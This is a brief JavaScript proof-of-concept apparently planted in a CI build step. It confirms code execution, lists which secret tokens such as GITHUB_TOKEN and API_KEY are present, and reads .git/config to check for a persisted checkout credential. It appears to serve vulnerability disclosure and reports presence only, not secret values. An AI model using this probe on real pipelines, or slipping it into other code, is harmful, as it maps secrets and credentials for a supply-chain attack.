const env = ["FRONTEND_URL","API_KEY","API_LANG","API_COUNTRY","LHCI_GITHUB_APP_TOKEN","GITHUB_TOKEN"];
console.log("POC-VERIFIED");
console.log("POC-INFO sink=yarn-build event=" + process.env.GITHUB_EVENT_NAME + " repo=" + process.env.GITHUB_REPOSITORY + " env_nonempty=" + env.filter(n => process.env[n]).join(","));
const fs = require("fs");
try { const cfg = fs.readFileSync(".git/config", "utf8"); console.log("POC-INFO checkout_credential_persisted=" + (cfg.includes("extraheader") ? "yes" : "no")); } catch (e) { console.log("POC-INFO checkout_credential_persisted=unknown"); }
